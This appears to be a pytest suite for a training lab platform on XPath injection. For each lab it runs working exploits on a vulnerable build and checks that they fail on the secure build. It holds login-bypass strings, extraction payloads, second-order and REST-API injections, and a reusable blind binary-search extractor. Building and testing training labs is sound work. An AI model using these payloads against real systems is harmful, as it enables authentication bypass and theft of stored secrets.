"""Every lab, end to end, through NexaCorp Portal: the exploit solves it on the vulnerable build, and the same
exploit fails (and the lab stays unsolved) on the secure build while the legitimate feature keeps working.

The payloads here are the ones the walkthroughs teach. Blind labs run a real extractor: a binary search over the
lab's alphabet with the XPath 1.0 index trick, about five requests per character.
"""
from __future__ import annotations

import base64
import json
import re
import time
import urllib.parse

import pytest

from conftest import LAB_IDS, MANIFESTS, PASSWORD, Portal

q = urllib.parse.quote


def secret_spec(lab: str) -> dict:
    return MANIFESTS[lab]["secrets"][0]


def extract(oracle, value_expr: str, alphabet: str, length: int, prefix: str = "") -> str:
    """Recover a value one character at a time. `oracle(cond)` returns the truth of an XPath 1.0 condition.
    Relational operators compare numbers in XPath 1.0, so the character is located by its index in the alphabet:
    string-length(substring-before(ALPHABET, substring(VALUE, n, 1))) < k."""
    out = ""
    start = len(prefix) + 1
    for pos in range(start, start + length):
        lo, hi = 0, len(alphabet)          # answer index in [lo, hi)
        while hi - lo > 1:
            mid = (lo + hi) // 2
            cond = f"string-length(substring-before('{alphabet}', substring({value_expr},{pos},1))) < {mid}"
            if oracle(cond):
                hi = mid
            else:
                lo = mid
        out += alphabet[lo]
    return prefix + out


# --------------------------------------------------------------------------------------- flows
class Flow:
    account: str | None = None          # employee username, or None
    customer: str | None = None         # customer e-mail

    def session(self) -> Portal:
        p = Portal()
        if self.account:
            r = p.login(self.account)
            assert r.status_code == 200 and "/login" not in r.url, f"sign-in as {self.account} failed"
        if self.customer:
            r = p.customer_login(self.customer)
            assert r.status_code == 200 and "/account/login" not in r.url, "customer sign-in failed"
        return p

    def legit(self, p: Portal) -> None:
        raise NotImplementedError

    def exploit(self, p: Portal) -> bool:
        """Run the exploit; return True when the application showed its effect."""
        raise NotImplementedError


class Auth01(Flow):
    def legit(self, p):
        r = Portal().login("jordan.reyes")
        assert "/dashboard" in r.url and "Jordan Reyes" in r.text

    def exploit(self, p):
        p = Portal()
        r = p.login("amelia.hart' or 'a'='b", "not-her-password")
        return "/dashboard" in r.url and "Amelia Hart" in r.text


class Auth02(Flow):
    def legit(self, p):
        r = Portal().customer_login("accounts@fennwick-bakeries.example")
        assert r.url.rstrip("/").endswith("/account") and "Fennwick Bakeries" in r.text
        # the exactly-one rule refuses an injection that matches every account
        r = Portal().customer_login("' or 1=1 or 'a'='b", "x")
        assert "/account/login" in r.url or "couldn" in r.text

    def exploit(self, p):
        r = Portal().customer_login("nobody@example.com' or contains(., 'Halvorsen') or 'a'='b", "x")
        return "Halvorsen Maritime" in r.text and "/account/login" not in r.url


class Inj01(Flow):
    account = "jordan.reyes"

    def legit(self, p):
        r = p.get("/employees?q=" + q("Reyes"))
        assert "Jordan Reyes" in r.text and "Tomasz Wierzbicki" not in r.text

    def exploit(self, p):
        r = p.get("/employees?q=" + q("x') or ('1'='1"))
        return "Tomasz Wierzbicki" in r.text


class Inj02(Flow):
    account = "jordan.reyes"

    def legit(self, p):
        r = p.get("/departments?code=FIN")
        assert r.status_code == 200 and "Finance" in r.text

    def exploit(self, p):
        r = p.get("/departments?code=" + q("x' or @published='false' or 'a'='b"))
        return "Corporate Development" in r.text


class Inj03(Flow):
    account = "jordan.reyes"

    def legit(self, p):
        r = p.get("/projects?year=2026&status=all")
        assert r.status_code == 200 and "PRJ-2026-" in r.text and "Project Halcyon" not in r.text

    def exploit(self, p):
        r = p.get("/projects?status=all&year=" + q("2026 or 1=1"))
        return "Project Halcyon" in r.text


class Ext01(Flow):
    account = "jordan.reyes"

    def legit(self, p):
        r = p.get("/employees/E1003?section=contact")
        assert "priya.natarajan@nexacorp.example" in r.text

    def exploit(self, p):
        r = p.get("/employees/E1003?section=*")
        assert r.status_code == 200
        r = p.get("/employees/E1003?section=" + q("compensation/equity/@*|x"))
        return bool(re.search(r"EQ-[A-Z0-9]{10}", r.text))


class Ext02(Flow):
    account = "leo.martins"

    def legit(self, p):
        r = p.get("/customers/search?q=halvorsen")
        assert "Halvorsen Maritime" in r.text

    def exploit(self, p):
        r = p.get("/customers/search?q=" + q("zz')] | /crm/* | /x[('a"))
        r = p.get("/customers/search?q=" + q("zz')] | /crm/integrations//@* | /x[('a"))
        return bool(re.search(r"STL-[A-Z0-9]{10}", r.text))


class Blind01(Flow):
    account = "jordan.reyes"
    NONE = "No documents match"

    def legit(self, p):
        r = p.get("/documents/search?q=policy")
        assert self.NONE not in r.text and "Policy" in r.text

    def oracle(self, p, cond):
        r = p.get("/documents/search?q=" + q(f"policy') and ({cond}) and ('a'='a"))
        return self.NONE not in r.text

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("blind-document-search")
        code = extract(lambda c: self.oracle(p, c),
                       "/registry/document[@id='DOC-2026-0187']/release/@code", s["alphabet"], s["length"])
        r = p.form("/documents/DOC-2026-0187", "/documents/DOC-2026-0187/release", {"code": code})
        return "Valuation, financing and integration plan" in r.text


class Blind02(Flow):
    account = "nina.patel"

    def check(self, p, username):
        r = p.get("/onboarding/username-check?username=" + q(username))
        assert r.status_code == 200, r.text
        return r.json()["available"]

    def legit(self, p):
        assert self.check(p, "jordan.reyes") is False
        assert self.check(p, "d.kowalczyk") is False
        assert self.check(p, "new.starter") is True

    def oracle(self, p, cond):
        return self.check(p, f"x' or ({cond}) or 'a'='b") is False

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("blind-username-availability")
        pw = extract(lambda c: self.oracle(p, c),
                     "/directory/onboarding/request[username='d.kowalczyk']/temporary-password",
                     s["alphabet"], s["length"])
        r = Portal().form("/onboarding/activate", "/onboarding/activate",
                          {"username": "d.kowalczyk", "temporary_password": pw,
                           "new_password": "Correct-Horse-2026", "confirm_password": "Correct-Horse-2026"})
        return "/dashboard" in r.url and "Dawid Kowalczyk" in r.text


class Err01(Flow):
    account = "leo.martins"

    def legit(self, p):
        r = p.get("/analytics/revenue?segment=Gold")
        assert r.status_code == 200 and "could not be generated" not in r.text

    def exploit(self, p):
        r = p.get("/analytics/revenue?segment=" + q("'"))
        assert "could not be generated" in r.text or "unavailable" in r.text.lower()
        r = p.get("/analytics/revenue?segment=" + q("x'] | //@reference | /x[@y='"))
        return bool(re.search(r"TRF-[A-Z0-9]{10}", r.text))


class Err02(Flow):
    customer = None

    def legit(self, p):
        r = Portal().form("/account/forgot", "/account/forgot",
                          {"number": "CA-10023", "email": "someone@example.com"})
        assert r.status_code == 200 and "e-mailed a link" in r.text

    def oracle(self, p, cond):
        r = p.form("/account/forgot", "/account/forgot",
                   {"number": "CA-10023", "email": f"x' or ({cond} and count('e')) or 'a'='b"})
        return r.status_code == 500

    def exploit(self, p):
        p = Portal()
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("error-password-recovery")
        code = extract(lambda c: self.oracle(p, c),
                       "/crm/portal-accounts/account[number='CA-10587']/recovery/@code", s["alphabet"], s["length"])
        r = Portal().form("/account/recover", "/account/recover",
                          {"number": "CA-10587", "code": code, "new_password": "Correct-Horse-2026",
                           "confirm_password": "Correct-Horse-2026"})
        return "Brightwater Clinics" in r.text and "/account/recover" not in r.url


class Xp01(Flow):
    account = "jordan.reyes"

    def legit(self, p):
        r = p.get("/organization?unit=OPS")
        assert r.status_code == 200 and "Operations" in r.text

    def oracle(self, p, cond):
        return p.get("/organization?unit=" + q(f"OPS' and ({cond}) and 'a'='a")).status_code == 200

    def exploit(self, p):
        # the walkthrough's mapping steps, checked against the real document
        assert self.oracle(p, "count(/*/*)=2")
        assert self.oracle(p, "string-length(name(/*/*[2]))=10")
        assert self.oracle(p, "substring(name(/*/*[2]),1,1)='g'")
        assert self.oracle(p, "count(/*/*[2]/comment())=1")
        assert self.oracle(p, "name(/*/*[2]/*[1]/*[1]/*[1]/@*[2])='label'")
        s = secret_spec("xpath1-org-chart-traversal")
        code = extract(lambda c: self.oracle(p, c), "/*/*[2]/*[1]/*[1]/*[1]/@*[2]", s["alphabet"], s["length"])
        r = p.form("/organization/briefings", "/organization/briefings", {"codename": code})
        return "Strategy Committee briefing" in r.text


class Xp02(Flow):
    account = "jordan.reyes"
    NONE = "No documents match"

    def run(self, p, filt):
        return p.get("/documents/search/advanced?filter=" + q(filt))

    def legit(self, p):
        r = self.run(p, "type='policy' and version >= 2")
        assert r.status_code == 200 and self.NONE not in r.text and "Policy" in r.text

    def oracle(self, p, cond):
        r = self.run(p, f"type='policy' and following::archive[@id='LH-2026-03' and ({cond})]")
        return self.NONE not in r.text and "couldn't be understood" not in r.text

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("xpath1-expert-search-axes")
        pw = extract(lambda c: self.oracle(p, c), "@passphrase", s["alphabet"], s["length"])
        r = p.form("/documents/archives/LH-2026-03", "/documents/archives/LH-2026-03", {"passphrase": pw})
        return "Orion Freight" in r.text and "isn't valid" not in r.text


class So01(Flow):
    account = "jordan.reyes"

    def save(self, p, name, dept, keyword):
        return p.form("/employees/saved", "/employees/saved",
                      {"action": "save", "name": name, "department": dept, "keyword": keyword})

    def legit(self, p):
        r = self.save(p, "Finance colleagues", "FIN", "")
        assert r.status_code == 200
        assert "Finance colleagues" in p.get("/dashboard").text

    def exploit(self, p):
        r = self.save(p, "Finance archive", "FIN", "zz') or (@status='leaver")
        assert r.status_code == 200 and "Callum Rhodes" not in r.text     # nothing happens when it is saved
        return "Callum Rhodes" in p.get("/dashboard").text


class So02(Flow):
    account = "leo.martins"

    def create_and_run(self, p, region):
        r = p.form("/admin/reports/new", "/admin/reports/new",
                   {"name": f"Regional accounts {region[:4]}", "region": region, "segment": "Silver",
                    "columns": ["name", "region", "segment"]})
        m = re.search(r"/admin/reports/(RPT-\d+)", r.url)
        if not m:
            return None
        r = p.form(f"/admin/reports/{m.group(1)}", f"/admin/reports/{m.group(1)}/run", {})
        m = re.search(r"/admin/reports/runs/(RUN-\d+)", r.url)
        assert m, r.url
        deadline = time.time() + 30
        while time.time() < deadline:
            r = p.get(f"/admin/reports/runs/{m.group(1)}")
            if "Queued" not in r.text:
                return r
            time.sleep(1)
        raise AssertionError("report run never left the queue")

    def legit(self, p):
        r = self.create_and_run(p, "EMEA")
        assert r is not None and "Orion Freight" not in r.text

    def exploit(self, p):
        r = self.create_and_run(p, "EMEA' or @watchlist='true' or 'a'='b")
        return r is not None and "Orion Freight Brokers" in r.text


API01_BODY = ("<employeeSearch><criteria><department>EXEC</department></criteria>"
              "<fields>{fields}</fields></employeeSearch>")


class Api01(Flow):
    def legit(self, p):
        token = p.api_token("jordan.reyes")
        r = p.api("/api/employees/search", API01_BODY.format(
            fields='<field path="name/display"/><field path="title"/>'), token)
        assert r.status_code == 200 and "Victoria Ashdown" in r.text

    def exploit(self, p):
        token = p.api_token("jordan.reyes")
        r = p.api("/api/employees/search", API01_BODY.format(fields='<field path="count(*)"/>'), token)
        assert ">11<" in r.text
        r = p.api("/api/employees/search", API01_BODY.format(fields='<field path="name(access/@*[3])"/>'), token)
        assert "provisioning-code" in r.text
        r = p.api("/api/employees/search",
                  API01_BODY.format(fields='<field path="access/@provisioning-code"/>'), token)
        return bool(re.search(r"BPC-[A-Z0-9]{10}", r.text))


API02_LEGIT = "<documentSearch><keywords>retention</keywords><classification>internal</classification></documentSearch>"
API02_EXPLOIT = ("<documentSearch><keywords>x&apos;) &#111;r (@classification=&apos;restricted</keywords>"
                 "<classification>internal</classification></documentSearch>")


class Api02(Flow):
    def legit(self, p):
        token = p.api_token("jordan.reyes")
        r = p.api("/api/documents/search", API02_LEGIT, token)
        assert r.status_code == 200 and "<documentSearchResponse" in r.text and 'classification="restricted"' not in r.text

    def exploit(self, p):
        token = p.api_token("jordan.reyes")
        # a plain quote never reaches the parser in the vulnerable build (raw-body filter)
        p.api("/api/documents/search", API02_LEGIT.replace("retention", "x' or 'a'='a"), token)
        r = p.api("/api/documents/search", API02_EXPLOIT, token)
        return "DOC-2026-0203" in r.text


# --------------------------------------------------------------------------------------- REST API labs (PLAN §13)
def b64url_json(value: dict) -> str:
    return base64.urlsafe_b64encode(json.dumps(value).encode()).decode().rstrip("=")


class RestFlow(Flow):
    """A Workplace REST API lab: jordan.reyes calls /api/v2 with a bearer token from /api/auth/token."""

    def token(self, p: Portal) -> str:
        if not getattr(p, "_bearer", None):
            p._bearer = p.api_token("jordan.reyes")
        return p._bearer


class Rest01(RestFlow):
    def legit(self, p):
        r = p.rest("GET", "/api/v2/sites/TOR/employees", self.token(p))
        assert r.status_code == 200 and r.json()["count"] > 0 and "Felix Hartmann" not in r.text

    def exploit(self, p):
        r = p.rest("GET", "/api/v2/sites/" + q("x' or @id='E1196", safe="") + "/employees", self.token(p))
        return r.status_code == 200 and "Felix Hartmann" in r.text


class Rest02(RestFlow):
    def sandbox_pin(self, p) -> int:
        doc = p.get("/api/v2/openapi.json").json()
        example = doc["paths"]["/partner/sessions"]["post"]["requestBody"]["content"]["application/json"]["schema"]
        return example["properties"]["pin"]["example"]

    def legit(self, p):
        r = p.rest("POST", "/api/v2/partner/sessions", json_body={"account": 10023, "pin": self.sandbox_pin(p)})
        assert r.status_code == 201 and r.json()["account"]["company"].startswith("Fennwick"), r.text
        me = p.rest("GET", "/api/v2/partner/account", r.json()["token"])
        assert me.status_code == 200 and me.json()["account"]["number"] == "CA-10023"
        r = p.rest("POST", "/api/v2/partner/sessions", json_body={"account": 10469, "pin": 11111111})
        assert r.status_code == 401

    def exploit(self, p):
        r = p.rest("POST", "/api/v2/partner/sessions", json_body={"account": 10469, "pin": "0 or number='CA-10469'"})
        if r.status_code != 201:
            return False
        me = p.rest("GET", "/api/v2/partner/account", r.json()["token"])
        return "Stonebridge Energy" in me.text and me.json()["account"]["number"] == "CA-10469"


class Rest03(RestFlow):
    def legit(self, p):
        r = p.rest("GET", "/api/v2/departments/FIN?fields=name,head,cost-centre", self.token(p))
        assert r.status_code == 200 and r.json()["fields"] == {"name": "Finance", "head": "Priya Natarajan",
                                                               "cost-centre": "CC-200"}

    def exploit(self, p):
        t = self.token(p)
        r = p.rest("GET", "/api/v2/departments/LEGAL?fields=" + q("name(/*),name(/*/*[3]/*)"), t)
        assert r.status_code == 200 and "cost-centres" in r.text
        r = p.rest("GET", "/api/v2/departments/LEGAL?fields=" + q(
            "name,/intranet/finance/cost-centres/cost-centre[@code='CC-700']/approval/@code"), t)
        return bool(re.search(r"AP-[A-Z0-9]{10}", r.text))


class Rest04(RestFlow):
    def legit(self, p):
        t = self.token(p)
        assert p.rest("GET", "/api/v2/customers/C-20402/balance", t).json()["annual_value"] == 26500
        assert p.rest("GET", "/api/v1/customer-balance?customer=C-20402", t).json()["annualValue"] == 26500

    def exploit(self, p):
        t = self.token(p)
        r = p.rest("GET", "/api/v1/customer-balance?customer=" + q("C-20402'"), t)
        assert r.status_code >= 400
        r = p.rest("GET", "/api/v1/customer-balance?customer=" + q(
            "x']/billing/annual-value | /crm/integrations/payments/settlement/@account-ref | /crm/customers/customer[@id='x"), t)
        return bool(re.search(r"STL-[A-Z0-9]{10}", r.text))


class Rest05(RestFlow):
    def legit(self, p):
        t = self.token(p)
        first = p.rest("GET", "/api/v2/documents?type=policy&limit=5", t).json()
        assert len(first["items"]) == 5 and first["next"]
        second = p.rest("GET", "/api/v2/documents?limit=5&cursor=" + first["next"], t).json()
        assert second["items"] and second["items"][0]["id"] != first["items"][0]["id"]
        assert all(item["id"] != "DOC-2026-0064" for item in first["items"] + second["items"])

    def oracle(self, p, cond):
        cursor = b64url_json({"t": f"policy' and ({cond}) and 'a'='a", "o": 0})
        r = p.rest("GET", "/api/v2/documents?limit=1&cursor=" + cursor, self.token(p))
        return r.status_code == 200 and bool(r.json()["items"])

    def exploit(self, p):
        assert self.oracle(p, "'a'='a'") and not self.oracle(p, "'a'='b'")
        s = secret_spec("rest-document-feed-cursor")
        code = extract(lambda c: self.oracle(p, c), "/registry/document[@id='DOC-2026-0064']/release/@code",
                       s["alphabet"], s["length"])
        r = p.rest("POST", "/api/v2/documents/DOC-2026-0064/release", self.token(p), json_body={"code": code})
        return r.status_code == 200 and "Supplier Security Policy" in r.text


class Rest06(RestFlow):
    PAYLOAD = "E1002' or 'a'='b']/hr-record | /directory/employee[@id='x"

    def batch(self, p, path):
        return p.rest("POST", "/api/v2/batch", self.token(p),
                      json_body={"requests": [{"id": "a", "method": "GET", "path": path}]})

    def legit(self, p):
        r = p.rest("GET", "/api/v2/employees/E1004/card", self.token(p))
        assert r.status_code == 200 and r.json()["card"]["title"] == "Chief Technology Officer"
        r = self.batch(p, "/employees/E1004/card")
        assert r.status_code == 200 and r.json()["responses"][0]["body"]["card"]["title"] == "Chief Technology Officer"
        assert p.rest("GET", "/api/v2/employees/E1002%27/card", self.token(p)).status_code == 400

    def exploit(self, p):
        r = self.batch(p, "/employees/" + q(self.PAYLOAD, safe="") + "/card")
        return r.status_code == 200 and bool(re.search(r"ER-[A-Z0-9]{10}", r.text))


class Rest07(RestFlow):
    def put_territory(self, p, region):
        return p.rest("POST", "/api/v2/me/territory", self.token(p), json_body={"region": region},
                      headers={"X-HTTP-Method-Override": "PUT"})

    def legit(self, p):
        r = p.rest("PUT", "/api/v2/me/territory", self.token(p), json_body={"region": "NA"})
        assert r.status_code == 405                         # the edge forwards GET and POST only
        assert self.put_territory(p, "NA").status_code == 200
        r = p.rest("GET", "/api/v2/me/pipeline", self.token(p))
        assert r.status_code == 200 and r.json()["customers"] and "Marlowe Trading" not in r.text

    def exploit(self, p):
        r = self.put_territory(p, "NA' or @id='C-20555' or 'a'='b")
        assert "Marlowe Trading" not in r.text              # nothing happens when it is stored
        return "Marlowe Trading" in p.rest("GET", "/api/v2/me/pipeline", self.token(p)).text


class Rest08(RestFlow):
    def search(self, p, body, content_type):
        return p.rest("POST", "/api/v2/documents/search", self.token(p), body=body, content_type=content_type)

    def legit(self, p):
        r = self.search(p, json.dumps({"keywords": "security", "type": "policy"}), "application/json")
        assert r.status_code == 200 and r.json()["count"] > 0
        x = self.search(p, "<search><keywords>security</keywords><type>policy</type></search>", "application/xml")
        assert x.json() == r.json()
        assert self.search(p, json.dumps({"keywords": "x') or ('1'='1"}), "application/json").status_code == 400

    def exploit(self, p):
        r = self.search(p, "<search><keywords>x') or @id='DOC-2026-0227' or contains(title,'x</keywords></search>",
                        "application/xml")
        return r.status_code == 200 and "DOC-2026-0227" in r.text


class Rest09(RestFlow):
    PASS = "/directory/succession/plan[@id='SP-03']/@passphrase"

    def count(self, p, **params):
        r = p.rest("GET", "/api/v2/internal/headcount?" + urllib.parse.urlencode(params), self.token(p))
        assert r.status_code == 200, r.text
        return r.json()["count"]

    def legit(self, p):
        assert 0 < self.count(p, department="FIN") < self.count(p)
        assert "/internal/headcount" not in p.get("/api/v2/openapi.json").text
        assert "/internal/headcount" in p.get("/api/v2/api-docs").text

    def exploit(self, p):
        s = secret_spec("rest-internal-headcount-count")
        length = self.count(p, where=f"position() <= string-length({self.PASS})")
        assert length == len(s["prefix"]) + s["length"]
        value = s["prefix"] + "".join(
            s["alphabet"][self.count(p, where=f"position() <= string-length(substring-before('{s['alphabet']}', "
                                              f"substring({self.PASS},{n},1)))")]
            for n in range(len(s["prefix"]) + 1, length + 1))
        r = p.rest("POST", "/api/v2/briefings/SP-03/open", self.token(p), json_body={"passphrase": value})
        return r.status_code == 200 and "Chief Financial Officer" in r.text


FLOWS = {
    "auth-employee-signin": Auth01(), "auth-customer-portal": Auth02(), "basic-employee-directory": Inj01(),
    "basic-department-lookup": Inj02(), "basic-project-year-filter": Inj03(), "extract-profile-sections": Ext01(),
    "extract-customer-search-union": Ext02(), "blind-document-search": Blind01(),
    "blind-username-availability": Blind02(), "error-revenue-analytics": Err01(),
    "error-password-recovery": Err02(), "xpath1-org-chart-traversal": Xp01(), "xpath1-expert-search-axes": Xp02(),
    "second-order-saved-searches": So01(), "second-order-report-builder": So02(), "api-employee-lookup": Api01(),
    "api-document-search": Api02(),
    "rest-site-directory-path": Rest01(), "rest-partner-pin-types": Rest02(), "rest-department-field-selection": Rest03(),
    "rest-legacy-v1-balance": Rest04(), "rest-document-feed-cursor": Rest05(), "rest-batch-employee-cards": Rest06(),
    "rest-territory-method-override": Rest07(), "rest-search-content-types": Rest08(),
    "rest-internal-headcount-count": Rest09(),
}


def test_every_manifest_has_a_flow():
    assert sorted(FLOWS) == sorted(LAB_IDS)


@pytest.mark.parametrize("lab", LAB_IDS)
def test_lab_vulnerable_then_secure(lab, validator):
    flow = FLOWS[lab]
    try:
        # vulnerable build: the exploit works and the validator observes it
        validator.prepare(lab, "vulnerable")
        p = flow.session()
        flow.legit(p)
        assert flow.exploit(p), f"{lab}: the exploit did not work on the vulnerable build"
        state = validator.wait_solved(lab)
        assert state.get("solved"), f"{lab}: not marked solved: {state}"
        assert state.get("evidence"), f"{lab}: solved without evidence"

        # secure build: the same exploit fails, the lab stays unsolved, the feature still works
        validator.prepare(lab, "secure")
        p = flow.session()
        try:
            worked = flow.exploit(p)
        except AssertionError:
            worked = False          # the exploit could not even get started (the oracle never flips)
        assert not worked, f"{lab}: the exploit still works on the secure build"
        time.sleep(2)
        assert not validator.lab(lab).get("solved"), f"{lab}: solved on the secure build"
        flow.legit(flow.session())
    finally:
        validator.prepare(lab, "vulnerable")
